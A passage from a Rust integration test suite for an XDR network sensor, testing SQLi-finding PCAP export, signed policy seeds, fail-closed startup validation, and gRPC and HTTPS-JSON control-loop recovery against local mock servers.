            e.class_uid == 2004
                && e.attributes.get("rule_id").map(String::as_str)
                    == Some("builtin.http.sqli_union")
        })
        .expect("fragmented SQLi finding");
    let expected_cid = community_id_v1(
        0,
        IP_PROTO_TCP,
        IpAddr::V4(Ipv4Addr::from(cli)),
        IpAddr::V4(Ipv4Addr::from(srv)),
        47000,
        80,
    );
    assert_eq!(finding.community_id, expected_cid);

    let (put_url, put_rx) = spawn_mock_put_server("200 OK").await;
    let cmd = Command {
        id: uuid::Uuid::new_v4().to_string(),
        kind: CommandKind::FetchArtifact as i32,
        artifact: Some(ArtifactRequest {
            source_kind: ArtifactSourceKind::NetworkPcap as i32,
            artifact_id: expected_cid,
            upload_url: put_url,
            ..Default::default()
        }),
        ..Default::default()
    };
    let (st, det, _rec) = forensics.execute_fetch_artifact(&cmd).await;
    assert_eq!(st, Status::Succeeded, "{det}");
    let (_head, pcap_body) = put_rx.await.unwrap();

    let mut reader = PcapReader::new(Cursor::new(pcap_body)).expect("valid sliced pcap");
    let mut recovered = Vec::new();
    while let Some(p) = reader.read_next().unwrap() {
        recovered.push(p.data);
    }
    assert_eq!(
        recovered.len(),
        4,
        "exported PCAP must include SYN, SYN-ACK, leading Fragment 0, AND final Fragment 1"
    );
    assert_eq!(recovered[0], p_syn);
    assert_eq!(recovered[1], p_synack);
    assert_eq!(recovered[2], p_frag0);
    assert_eq!(recovered[3], p_frag1);

    // 2. Explicit remote policy `"community_id_seed": 0` MUST be honored over non-zero default_seed (777),
    //    while a policy omitting `community_id_seed` inherits default_seed (777)!
    let pol_sk = SigningKey::from_bytes(&[71u8; 32]);
    let trust = TrustState {
        policy_signer: Some(RoleKey {
            pubkey: pol_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        ..TrustState::default()
    };
    let mgr_seeded = PolicyManager::new(dir.0.join("seeded.dsse.json"), 777).unwrap();

    // Version 2: omits `community_id_seed` -> inherits default_seed = 777.
    let bundle_omit = PolicyBundlePayload {
        scope: "fleet".into(),
        policy_kind: POLICY_KIND_NETWORK.into(),
        policy_version: 2,
        key_epoch: 1,
        raw_policy: r#"{"policy_version":2}"#.into(),
    };
    let env_omit = dsse::sign(
        PAYLOAD_TYPE_POLICY_BUNDLE,
        serde_json::to_vec(&bundle_omit).unwrap(),
        &pol_sk,
    );
    mgr_seeded
        .apply_dsse_bundle(&trust, "agent-1", &env_omit, &health)
        .unwrap();
    assert_eq!(
        mgr_seeded.load().policy.community_id_seed,
        777,
        "omitted community_id_seed should fall back to default_seed"
    );

    // Version 3: explicitly specifies `"community_id_seed": 0` -> MUST stay 0!
    let bundle_zero = PolicyBundlePayload {
        scope: "fleet".into(),
        policy_kind: POLICY_KIND_NETWORK.into(),
        policy_version: 3,
        key_epoch: 1,
        raw_policy: r#"{"policy_version":3,"community_id_seed":0}"#.into(),
    };
    let env_zero = dsse::sign(
        PAYLOAD_TYPE_POLICY_BUNDLE,
        serde_json::to_vec(&bundle_zero).unwrap(),
        &pol_sk,
    );
    mgr_seeded
        .apply_dsse_bundle(&trust, "agent-1", &env_zero, &health)
        .unwrap();
    assert_eq!(
        mgr_seeded.load().policy.community_id_seed,
        0,
        "explicit community_id_seed: 0 in remote policy MUST NOT be overwritten by default_seed"
    );

    // 3. Invalid XDR_COMMUNITY_ID_SEED ("70000" / "abc") fails closed at startup!
    for bad_seed in ["70000", "abc"] {
        let out = std::process::Command::new(env!("CARGO_BIN_EXE_xdr-ndr-sensor"))
            .arg("daemon")
            .env("XDR_COMMUNITY_ID_SEED", bad_seed)
            .env("XDR_CONTROL_MODE", "static")
            .output()
            .expect("run xdr-ndr-sensor subprocess");
        assert!(
            !out.status.success(),
            "invalid XDR_COMMUNITY_ID_SEED={bad_seed:?} must fail closed at startup"
        );
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr.contains("XDR_COMMUNITY_ID_SEED"),
            "stderr should cite XDR_COMMUNITY_ID_SEED: {stderr}"
        );
    }
}

struct ReconnectAndRetryMockGrpcServer {
    assigned_agent_id: String,
    first_conn_commands: Mutex<Vec<DsseEnvelope>>,
    stream_connections: Arc<AtomicU64>,
    report_attempts: Arc<AtomicU64>,
    fail_first_report: AtomicBool,
    reported_receipts: Arc<Mutex<Vec<CommandResult>>>,
}

#[tonic::async_trait]
impl AgentService for ReconnectAndRetryMockGrpcServer {
    async fn register(
        &self,
        _request: tonic::Request<RegisterRequest>,
    ) -> Result<tonic::Response<RegisterResponse>, tonic::Status> {
        Ok(tonic::Response::new(RegisterResponse {
            agent_id: self.assigned_agent_id.clone(),
            ..Default::default()
        }))
    }

    async fn report_health(
        &self,
        _request: tonic::Request<HealthRequest>,
    ) -> Result<tonic::Response<HealthAck>, tonic::Status> {
        Ok(tonic::Response::new(HealthAck::default()))
    }

    type CommandsStream =
        Pin<Box<dyn Stream<Item = Result<DsseEnvelope, tonic::Status>> + Send + 'static>>;

    async fn commands(
        &self,
        request: tonic::Request<tonic::Streaming<CommandResult>>,
    ) -> Result<tonic::Response<Self::CommandsStream>, tonic::Status> {
        let mut inbound = request.into_inner();
        let _handshake = tokio_stream::StreamExt::next(&mut inbound).await;
        let conn_no = self.stream_connections.fetch_add(1, Ordering::SeqCst) + 1;
        let envs = if conn_no == 1 {
            std::mem::take(&mut *self.first_conn_commands.lock().unwrap())
        } else {
            Vec::new()
        };
        let (tx, rx) = tokio::sync::mpsc::channel(16);
        tokio::spawn(async move {
            for env in envs {
                if tx.send(Ok(env)).await.is_err() {
                    break;
                }
            }
            if conn_no == 1 {
                // Force stream disconnect while slow FETCH_ARTIFACT is still in flight!
                tokio::time::sleep(Duration::from_millis(150)).await;
                drop(tx);
            } else {
                while let Some(Ok(_)) = tokio_stream::StreamExt::next(&mut inbound).await {}
            }
        });
        Ok(tonic::Response::new(Box::pin(ReceiverStream::new(rx))))
    }

    async fn report_command_result(
        &self,
        request: tonic::Request<CommandResult>,
    ) -> Result<tonic::Response<CommandResultAck>, tonic::Status> {
        self.report_attempts.fetch_add(1, Ordering::SeqCst);
        if self.fail_first_report.swap(false, Ordering::SeqCst) {
            return Err(tonic::Status::unavailable("transient backend error"));
        }
        let res = request.into_inner();
        let cmd_id = res.command_id.clone();
        self.reported_receipts.lock().unwrap().push(res);
        Ok(tonic::Response::new(CommandResultAck {
            command_id: cmd_id,
        }))
    }

    type DownloadAgentStream =
        Pin<Box<dyn Stream<Item = Result<AgentChunk, tonic::Status>> + Send + 'static>>;

    async fn download_agent(
        &self,
        _request: tonic::Request<DownloadRequest>,
    ) -> Result<tonic::Response<Self::DownloadAgentStream>, tonic::Status> {
        Err(tonic::Status::unimplemented("not used"))
    }
}

#[tokio::test]
async fn rev_m10_h02_h03_grpc_reconnect_receipt_survival_hb_retry_and_otlp_http_json_probe_layer() {
    let dir = TempDir::new("rev-m10-h02-h03");
    let enrolled_id = uuid::Uuid::new_v4().to_string();
    let health = SensorHealth::new();
    let queue =
        SpoolQueue::open(&dir.0.join("spool"), 16 * 1024 * 1024, Arc::clone(&health)).unwrap();

    // 1. REV-H02 & REV-H03: ResourceMeta.probe_layer == "network", query-preserving URL
    //    normalization (`/?tenant=prod` -> `/v1/logs?tenant=prod`), and JSON OTLP/HTTP
    //    response verification (reject partialSuccess JSON, accept `{}`).
    let meta = build_resource_meta(&enrolled_id, "direct");
    assert_eq!(meta.probe_layer, "network");

    let sample_ev =
        xdr_ndr_sensor::ocsf::build_keepalive_event(&enrolled_id, 60, &health.snapshot());
    queue
        .with_spool(|s| s.append_with_priority(vec![sample_ev], false))
        .unwrap();

    let otlp_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let otlp_addr = otlp_listener.local_addr().unwrap();
    let otlp_srv = tokio::spawn(async move {
        let responses: [&str; 2] = [
            r#"{"partialSuccess":{"rejectedLogRecords":1,"errorMessage":"rate limited"}}"#,
            "{}",
        ];
        for resp_body in responses {
            let (mut sock, _) = otlp_listener.accept().await.unwrap();
            let mut raw = Vec::new();
            let mut buf = [0u8; 4096];
            let header_end = loop {
                let n = sock.read(&mut buf).await.unwrap();
                raw.extend_from_slice(&buf[..n]);
                if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                    break pos + 4;
                }
            };
            let head = String::from_utf8_lossy(&raw[..header_end]).into_owned();
            assert!(
                head.starts_with("POST /v1/logs?tenant=prod HTTP/1.1"),
                "URL normalization must insert /v1/logs while preserving query string: {head}"
            );
            let cl: usize = head
                .lines()
                .find_map(|l| {
                    let (k, v) = l.split_once(':')?;
                    k.trim()
                        .eq_ignore_ascii_case("content-length")
                        .then(|| v.trim().parse().ok())
                        .flatten()
                })
                .unwrap_or(0);
            while raw.len() < header_end + cl {
                let n = sock.read(&mut buf).await.unwrap();
                raw.extend_from_slice(&buf[..n]);
            }
            let decoded =
                ExportLogsServiceRequest::decode(&raw[header_end..header_end + cl]).unwrap();
            let res_attrs = &decoded.resource_logs[0]
                .resource
                .as_ref()
                .unwrap()
                .attributes;
            let has_probe_layer = res_attrs.iter().any(|kv| {
                kv.key == "xdr.probe_layer"
                    && matches!(
                        kv.value.as_ref().and_then(|v| v.value.as_ref()),
                        Some(xdr_proto::pb::otel::common::v1::any_value::Value::StringValue(s))
                        if s == "network"
                    )
            });
            assert!(
                has_probe_layer,
                "OTLP Resource must carry xdr.probe_layer = \"network\""
            );

            let resp_head = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                resp_body.len()
            );
            sock.write_all(resp_head.as_bytes()).await.unwrap();
            sock.write_all(resp_body.as_bytes()).await.unwrap();
        }
    });

    let mut exporter = DataExporter::from_config(
        DataSinkKind::OtlpHttp,
        meta,
        Some(&format!("http://{otlp_addr}/?tenant=prod")),
        None,
    )
    .unwrap();
    assert!(
        exporter.drain_spool(&queue).await.is_err(),
        "JSON partialSuccess with rejectedLogRecords=1 must fail and keep spool batch"
    );
    assert_eq!(queue.with_spool(|s| Ok(s.batches())).unwrap(), 1);
    assert_eq!(
        exporter.drain_spool(&queue).await.unwrap(),
        1,
        "empty JSON object {{}} must ACK and clear spool batch"
    );
    assert_eq!(queue.with_spool(|s| Ok(s.batches())).unwrap(), 0);
    otlp_srv.await.unwrap();

    // 2. REV-M10: Hoisted `done_rx` preserves in-flight background FETCH_ARTIFACT across
    //    gRPC reconnect AND `hb_timer.tick()` retries transiently failed ReportCommandResult!
    let cmd_sk = SigningKey::from_bytes(&[88u8; 32]);
    let trust = TrustState {
        root: None,
        command_signer: Some(RoleKey {
            pubkey: cmd_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        policy_signer: None,
        release_signer: None,
    };
    let policy_mgr = PolicyManager::new(dir.0.join("network-policy.dsse.json"), 0).unwrap();
    let ring = PcapRing::open(&dir.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("carved"), 256 * 1024).unwrap();
    let blob = b"\x7fELF\x02\x01reconnect-surviving-artifact";
    let blob_sha = hex_lower(&Sha256::digest(blob));
    vault.store_bytes(&blob_sha, blob).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        vault,
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    // Slow upload (600ms) finishes AFTER the first Commands stream disconnects (150ms) and reconnects!
    let (put_url, put_rx) =
        spawn_delayed_mock_put_server(Duration::from_millis(600), "200 OK").await;
    let now = now_unix_secs();
    let (fetch_cmd_id, fetch_env) = sign_openc2_envelope(
        &cmd_sk,
        &enrolled_id,
        OpenC2Action::Copy,
        OpenC2Target::XdrArtifact(xdr_proto::OpenC2ArtifactSpec {
            source_kind: xdr_proto::OpenC2ArtifactSourceKind::NetworkExtractedFile,
            path: String::new(),
            pid: 0,
            process_guid: String::new(),
            container_id: String::new(),
            max_bytes: 0,
            compress_gzip: false,
            expected_sha256: String::new(),
            upload_url: put_url,
            upload_headers: Default::default(),
            artifact_id: blob_sha,
        }),
        1,
        now,
    );

    let stream_connections = Arc::new(AtomicU64::new(0));
    let report_attempts = Arc::new(AtomicU64::new(0));
    let reported_receipts = Arc::new(Mutex::new(Vec::new()));
    let srv = ReconnectAndRetryMockGrpcServer {
        assigned_agent_id: enrolled_id.clone(),
        first_conn_commands: Mutex::new(vec![fetch_env]),
        stream_connections: Arc::clone(&stream_connections),
        report_attempts: Arc::clone(&report_attempts),
        fail_first_report: AtomicBool::new(true),
        reported_receipts: Arc::clone(&reported_receipts),
    };

    let grpc_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let grpc_addr = grpc_listener.local_addr().unwrap();
    let incoming = TcpListenerStream::new(grpc_listener);
    let srv_handle = tokio::spawn(async move {
        let _ = tonic::transport::Server::builder()
            .add_service(AgentServiceServer::new(srv))
            .serve_with_incoming(incoming)
            .await;
    });

    let shared_agent_id = Arc::new(ArcSwap::from_pointee("unregistered".to_string()));
    let (stop_tx, stop_rx) = tokio::sync::watch::channel(false);
    let ctrl_task = tokio::spawn(run_grpc_control_loop(
        ControlLoopContext {
            endpoint: format!("http://{grpc_addr}"),
            agent_id: Arc::clone(&shared_agent_id),
            queue: queue.clone(),
            trust: Arc::new(Mutex::new(trust)),
            policy_mgr: Arc::clone(&policy_mgr),
            forensics: Arc::clone(&forensics),
            health: Arc::clone(&health),
            keepalive_interval_secs: 1,
        },
        stop_rx,
    ));

    let (_head, uploaded_body) = tokio::time::timeout(Duration::from_secs(5), put_rx)
        .await
        .expect("upload completes across reconnect")
        .unwrap();
    assert_eq!(uploaded_body, blob);

    // Wait for:
    // 1) reconnect happened (`stream_connections >= 2`),
    // 2) first `ReportCommandResult` hit transient `Unavailable`,
    // 3) `hb_timer.tick()` retried `receipts.pending(&aid)` and succeeded!
    let wait_start = Instant::now();
    loop {
        let delivered = reported_receipts
            .lock()
            .unwrap()
            .iter()
            .any(|r| r.command_id == fetch_cmd_id && r.status() == Status::Succeeded);
        let pending_empty = queue
            .with_spool(|s| s.receipts.pending(&enrolled_id))
            .unwrap()
            .is_empty();
        if delivered
            && pending_empty
            && stream_connections.load(Ordering::SeqCst) >= 2
            && report_attempts.load(Ordering::SeqCst) >= 2
        {
            break;
        }
        assert!(
            wait_start.elapsed() < Duration::from_secs(8),
            "timed out waiting for reconnect delivery + hb_timer retry (conns={}, attempts={}, delivered={delivered}, pending_empty={pending_empty})",
            stream_connections.load(Ordering::SeqCst),
            report_attempts.load(Ordering::SeqCst)
        );
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    let _ = stop_tx.send(true);
    let _ = tokio::time::timeout(Duration::from_secs(3), ctrl_task).await;
    srv_handle.abort();
}

#[tokio::test]
async fn ndr_dispatcher_rejects_non_uuid_command_id_and_separates_reservation_failure_from_duplicate()
 {
    let tmp = TempDir::new("ndr-uuid-contract");
    let health = SensorHealth::new();
    health.set_capture_backend("pcap-replay");
    let queue =
        SpoolQueue::open(&tmp.0.join("spool"), 4 * 1024 * 1024, Arc::clone(&health)).unwrap();
    let policy_mgr = PolicyManager::new(tmp.0.join("network-policy.dsse.json"), 0).unwrap();
    let ring = PcapRing::open(&tmp.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&tmp.0.join("carved"), 256 * 1024).unwrap();
    let forensics = ForensicsManager::new(
        ring,
        vault,
        tmp.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    let cmd_sk = SigningKey::from_bytes(&[87u8; 32]);
    let mut trust = TrustState::default();
    trust
        .pin_tofu_command_signer(&cmd_sk.verifying_key().to_bytes())
        .unwrap();
    let trust = Arc::new(Mutex::new(trust));

    let agent_id = uuid::Uuid::new_v4().to_string();
    let dispatcher = ControlDispatcher::new(
        agent_id.clone(),
        queue.clone(),
        Arc::clone(&trust),
        Arc::clone(&policy_mgr),
        Arc::clone(&forensics),
        Arc::clone(&health),
    );
    let now = 1_700_000_000i64;

    // 1. Signed envelope with non-UUID command_id -> IgnoredUnauthenticated (no receipt persisted)
    let bad_env = OpenC2CommandEnvelope {
        command_id: format!("cmd-{agent_id}-1"),
        target_agent_id: agent_id.clone(),
        issued_unix: now - 5,
        expires_unix: now + 3600,
        key_epoch: 1,
        action: OpenC2Action::Delete,
        target: OpenC2Target::XdrAgent {
            target: String::new(),
        },
        args: std::collections::BTreeMap::new(),
    };
    let bad_pb = xdr_proto::trust::seal_openc2_command(&bad_env, &cmd_sk).unwrap();
    assert!(matches!(
        dispatcher.handle_dsse_envelope(&bad_pb, now).await,
        DispatchOutcome::IgnoredUnauthenticated(_)
    ));
    assert!(
        queue
            .with_spool(|s| s.receipts.pending(&agent_id))
            .unwrap()
            .is_empty()
    );

    // 2. Dispatcher constructed with non-UUID agent_id hitting Receipts::reserve Err ->
    //    ReservationFailed (NEVER misclassified as DuplicateSkipped or IgnoredUnauthenticated)
    let bad_agent_dispatcher = ControlDispatcher::new(
        "ndr-non-uuid".to_string(),
        queue.clone(),
        Arc::clone(&trust),
        Arc::clone(&policy_mgr),
        Arc::clone(&forensics),
        Arc::clone(&health),
    );
    let ok_cid = uuid::Uuid::new_v4().to_string();
    let ok_env = OpenC2CommandEnvelope {
        command_id: ok_cid.clone(),
        target_agent_id: "ndr-non-uuid".to_string(),
        issued_unix: now - 5,
        expires_unix: now + 3600,
        key_epoch: 1,
        action: OpenC2Action::Delete,
        target: OpenC2Target::XdrAgent {
            target: String::new(),
        },
        args: std::collections::BTreeMap::new(),
    };
    let ok_pb = xdr_proto::trust::seal_openc2_command(&ok_env, &cmd_sk).unwrap();
    assert!(matches!(
        bad_agent_dispatcher.handle_dsse_envelope(&ok_pb, now).await,
        DispatchOutcome::ReservationFailed(_)
    ));

    // Same for SafetyRejected branch when reserve fails: MUST return ReservationFailed, not DuplicateSkipped!
    let unsafe_env = OpenC2CommandEnvelope {
        command_id: uuid::Uuid::new_v4().to_string(),
        target_agent_id: "ndr-non-uuid".to_string(),
        issued_unix: now - 5,
        expires_unix: now + 3600,
        key_epoch: 1,
        action: OpenC2Action::Stop,
        target: OpenC2Target::Process {
            pid: 0,
            xdr_process_guid: String::new(),
        },
        args: std::collections::BTreeMap::new(),
    };
    let unsafe_pb = xdr_proto::trust::seal_openc2_command(&unsafe_env, &cmd_sk).unwrap();
    assert!(matches!(
        bad_agent_dispatcher
            .handle_dsse_envelope(&unsafe_pb, now)
            .await,
        DispatchOutcome::ReservationFailed(_)
    ));
}

#[tokio::test]
async fn ndr_control_loops_reject_empty_and_non_canonical_agent_id_without_exiting_and_recover() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use xdr_ndr_sensor::control::{run_grpc_control_loop, run_https_json_control_loop};

    let tmp_http = TempDir::new("ndr-http-bad-id");
    let tmp_grpc = TempDir::new("ndr-grpc-bad-id");

    let valid_http_id = uuid::Uuid::new_v4().to_string();
    let valid_grpc_id = uuid::Uuid::new_v4().to_string();

    // 1. Mock HTTPS-JSON server: first returns 200 with empty agent_id "" (previously caused
    //    permanent control-loop exit!), then returns canonical UUID on retry.
    let http_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let http_addr = http_listener.local_addr().unwrap();
    let http_attempts = Arc::new(AtomicU64::new(0));
    let http_attempts_srv = Arc::clone(&http_attempts);
    let valid_http_id_srv = valid_http_id.clone();
    let http_srv = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = http_listener.accept().await else {
                break;
            };
            let attempts = Arc::clone(&http_attempts_srv);
            let good_id = valid_http_id_srv.clone();
            tokio::spawn(async move {
                let mut raw = Vec::new();
                let mut buf = [0u8; 4096];
                loop {
                    let Ok(n) = sock.read(&mut buf).await else {
                        return;
                    };
                    if n == 0 {
                        break;
                    }
                    raw.extend_from_slice(&buf[..n]);
                    if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                        let head = String::from_utf8_lossy(&raw[..pos]).into_owned();
                        let cl: usize = head
                            .lines()
                            .find_map(|l| {
                                let (k, v) = l.split_once(':')?;
                                k.trim()
                                    .eq_ignore_ascii_case("content-length")
                                    .then(|| v.trim().parse().ok())
                                    .flatten()
                            })
                            .unwrap_or(0);
                        if raw.len() >= pos + 4 + cl {
                            break;
                        }
                    }
                }
                let head = String::from_utf8_lossy(&raw);
                let path = head
                    .lines()
                    .next()
                    .unwrap_or("")
                    .split_whitespace()
                    .nth(1)
                    .unwrap_or("");
                let resp_body = match path {
                    "/v1/xdr/enroll" => {
                        let n = attempts.fetch_add(1, Ordering::SeqCst);
                        let aid = if n == 0 { String::new() } else { good_id };
                        serde_json::to_vec(&HttpEnrollResponse {
                            agent_id: aid,
                            poll_interval_secs: Some(1),
                            command_signer_hex: None,
                            trust_rotation_dsse: None,
                            config_bundle_dsse: None,
                            policy_bundle_dsse: None,
                            release_manifest_dsse: None,
                            app_policy_bundle_dsse: None,
                            network_policy_bundle_dsse: None,
                            workload_isolated: false,
                        })
                        .unwrap()
                    }
                    "/v1/xdr/poll" => serde_json::to_vec(&HttpPollResponse {
                        next_poll_secs: Some(30),
                        trust_rotation_dsse: None,
                        config_bundle_dsse: None,
                        policy_bundle_dsse: None,
                        release_manifest_dsse: None,
                        app_policy_bundle_dsse: None,
                        network_policy_bundle_dsse: None,
                        workload_isolated: None,
                        commands: Vec::new(),
                    })
                    .unwrap(),
                    _ => b"{}".to_vec(),
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    resp_body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
                let _ = sock.write_all(&resp_body).await;
            });
        }
    });

    // 2. Mock gRPC server: first returns whitespace-padded UUID (MUST be rejected verbatim
    //    without mutating shared_agent_id or session), then returns canonical UUID on retry.
    struct BadThenGoodGrpcServer {
        attempts: Arc<AtomicU64>,
        good_id: String,
    }
    #[tonic::async_trait]
    impl AgentService for BadThenGoodGrpcServer {
        async fn register(
            &self,
            _request: tonic::Request<RegisterRequest>,
        ) -> Result<tonic::Response<RegisterResponse>, tonic::Status> {
            let n = self.attempts.fetch_add(1, Ordering::SeqCst);
            let aid = if n == 0 {
                format!(" {} ", self.good_id)
            } else {
                self.good_id.clone()
            };
            Ok(tonic::Response::new(RegisterResponse {
                agent_id: aid,
                ..Default::default()
            }))
        }
        async fn report_health(
            &self,
            _request: tonic::Request<HealthRequest>,
        ) -> Result<tonic::Response<HealthAck>, tonic::Status> {
            Ok(tonic::Response::new(HealthAck::default()))
        }
        type CommandsStream =
            Pin<Box<dyn Stream<Item = Result<DsseEnvelope, tonic::Status>> + Send + 'static>>;
        async fn commands(
            &self,
            _request: tonic::Request<tonic::Streaming<CommandResult>>,
        ) -> Result<tonic::Response<Self::CommandsStream>, tonic::Status> {
            let (_tx, rx) = tokio::sync::mpsc::channel(1);
            Ok(tonic::Response::new(Box::pin(ReceiverStream::new(rx))))
        }
        async fn report_command_result(
            &self,
            request: tonic::Request<CommandResult>,
        ) -> Result<tonic::Response<CommandResultAck>, tonic::Status> {
            Ok(tonic::Response::new(CommandResultAck {
                command_id: request.into_inner().command_id,
            }))
        }
        type DownloadAgentStream =
            Pin<Box<dyn Stream<Item = Result<AgentChunk, tonic::Status>> + Send + 'static>>;
        async fn download_agent(
            &self,
            _request: tonic::Request<DownloadRequest>,
        ) -> Result<tonic::Response<Self::DownloadAgentStream>, tonic::Status> {
            Err(tonic::Status::unimplemented("unused"))
        }
    }

    let grpc_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let grpc_addr = grpc_listener.local_addr().unwrap();
    let grpc_attempts = Arc::new(AtomicU64::new(0));
    let grpc_srv = tokio::spawn({
        let attempts = Arc::clone(&grpc_attempts);
        let good_id = valid_grpc_id.clone();
        async move {
            let _ = tonic::transport::Server::builder()
                .add_service(AgentServiceServer::new(BadThenGoodGrpcServer {
                    attempts,
                    good_id,
                }))
                .serve_with_incoming(TcpListenerStream::new(grpc_listener))
                .await;
        }
    });

    let mk_ctx = |tmp: &TempDir, endpoint: String| {
        let health = SensorHealth::new();
        let queue =
            SpoolQueue::open(&tmp.0.join("spool"), 4 * 1024 * 1024, Arc::clone(&health)).unwrap();
        let policy_mgr = PolicyManager::new(tmp.0.join("network-policy.dsse.json"), 0).unwrap();
        let ring = PcapRing::open(&tmp.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
        let vault = CarvedVault::open(&tmp.0.join("carved"), 256 * 1024).unwrap();
        let forensics = ForensicsManager::new(
            ring,
            vault,
            tmp.0.join("staging"),
            UploadSecurityPolicy::local_test_loopback(),
        )
        .unwrap();
        let shared = Arc::new(ArcSwap::from_pointee("unregistered".to_string()));
        let ctx = ControlLoopContext {
            endpoint,
            agent_id: Arc::clone(&shared),
            queue: queue.clone(),
            trust: Arc::new(Mutex::new(TrustState::default())),
            policy_mgr,
            forensics,
            health,
            keepalive_interval_secs: 30,
        };
        (ctx, shared, queue)
    };

    let (http_ctx, http_shared, http_queue) = mk_ctx(&tmp_http, format!("http://{http_addr}"));
    let (grpc_ctx, grpc_shared, grpc_queue) = mk_ctx(&tmp_grpc, format!("http://{grpc_addr}"));

    let (stop_tx, stop_rx_http) = tokio::sync::watch::channel(false);
    let stop_rx_grpc = stop_tx.subscribe();
    let http_task = tokio::spawn(run_https_json_control_loop(http_ctx, stop_rx_http));
    let grpc_task = tokio::spawn(run_grpc_control_loop(grpc_ctx, stop_rx_grpc));

    // After first attempt (~300ms), BOTH loops must still be unregistered and session unset!
    let first_deadline = Instant::now() + Duration::from_secs(3);
    while Instant::now() < first_deadline {
        if http_attempts.load(Ordering::SeqCst) >= 1 && grpc_attempts.load(Ordering::SeqCst) >= 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    tokio::time::sleep(Duration::from_millis(150)).await;
    assert_eq!(http_shared.load().as_str(), "unregistered");
    assert_eq!(grpc_shared.load().as_str(), "unregistered");
    assert!(http_queue.with_spool(|s| s.session()).unwrap().is_none());
    assert!(grpc_queue.with_spool(|s| s.session()).unwrap().is_none());
    assert!(
        !http_task.is_finished(),
        "HTTPS-JSON loop MUST NOT exit permanently when /v1/xdr/enroll returns empty agent_id"
    );

    // After the 5s retry sleep, BOTH loops recover cleanly onto canonical UUIDs!
    let recover_deadline = Instant::now() + Duration::from_secs(9);
    while Instant::now() < recover_deadline {
        if http_shared.load().as_str() == valid_http_id
            && grpc_shared.load().as_str() == valid_grpc_id
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert_eq!(http_shared.load().as_str(), valid_http_id);
    assert_eq!(grpc_shared.load().as_str(), valid_grpc_id);

    let _ = stop_tx.send(true);
    let _ = tokio::time::timeout(Duration::from_secs(3), http_task).await;
    let _ = tokio::time::timeout(Duration::from_secs(3), grpc_task).await;
    http_srv.abort();
    grpc_srv.abort();
}

#[test]
fn xdr_group_invalid_env_fails_closed_at_daemon_startup() {
    for bad_group in [" ", " dmz-net ", "prod*\n", "fleet", "group:dmz"] {
        let out = std::process::Command::new(env!("CARGO_BIN_EXE_xdr-ndr-sensor"))
            .arg("daemon")
            .env("XDR_GROUP", bad_group)
            .env("XDR_CONTROL_MODE", "static")
            .output()
            .expect("run xdr-ndr-sensor subprocess");
        assert!(
            !out.status.success(),
            "invalid XDR_GROUP={bad_group:?} must fail closed at startup"
        );
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr.contains("XDR_GROUP"),
            "stderr should cite XDR_GROUP for {bad_group:?}: {stderr}"
        );
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn xdr_group_registers_over_grpc_and_https_json_and_enforces_scoped_network_policy_end_to_end()
 {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio_stream::wrappers::TcpListenerStream;
    use xdr_ndr_sensor::control::{run_grpc_control_loop, run_https_json_control_loop};
    use xdr_proto::HttpEnrollRequest;

    let tmp_http = TempDir::new("ndr-http-group");
    let tmp_grpc = TempDir::new("ndr-grpc-group");

    let pol_sk = SigningKey::from_bytes(&[0x61u8; 32]);
    let trust = TrustState {
        policy_signer: Some(RoleKey {
            pubkey: pol_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        ..TrustState::default()
    };

    let v2_group_ok = sign_network_policy_bundle(
        &pol_sk,
        "group:dmz-net",
        &NetSecPolicy {
            policy_version: 2,
            ..NetSecPolicy::default()
        },
        1,
    );
    let v3_group_wrong = sign_network_policy_bundle(
        &pol_sk,
        "group:other",
        &NetSecPolicy {
            policy_version: 3,
            ..NetSecPolicy::default()
        },
        1,
    );
    let v4_service_rejected = sign_network_policy_bundle(
        &pol_sk,
        "service:foo",
        &NetSecPolicy {
            policy_version: 4,
            ..NetSecPolicy::default()
        },
        1,
    );

    let http_agent_id = uuid::Uuid::new_v4().to_string();
    let grpc_agent_id = uuid::Uuid::new_v4().to_string();

    // 1. Mock HTTPS-JSON server recording enroll labels["group"] and serving scoped bundles.
    let http_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let http_addr = http_listener.local_addr().unwrap();
    let http_seen_group = Arc::new(Mutex::new(None::<String>));
    let http_polls = Arc::new(AtomicU64::new(0));
    let http_srv = tokio::spawn({
        let seen_group = Arc::clone(&http_seen_group);
        let polls = Arc::clone(&http_polls);
        let aid = http_agent_id.clone();
        let boot_bundle = DsseDoc::from_pb(&v2_group_ok);
        let wrong_bundle = DsseDoc::from_pb(&v3_group_wrong);
        let svc_bundle = DsseDoc::from_pb(&v4_service_rejected);
        async move {
            loop {
                let Ok((mut sock, _)) = http_listener.accept().await else {
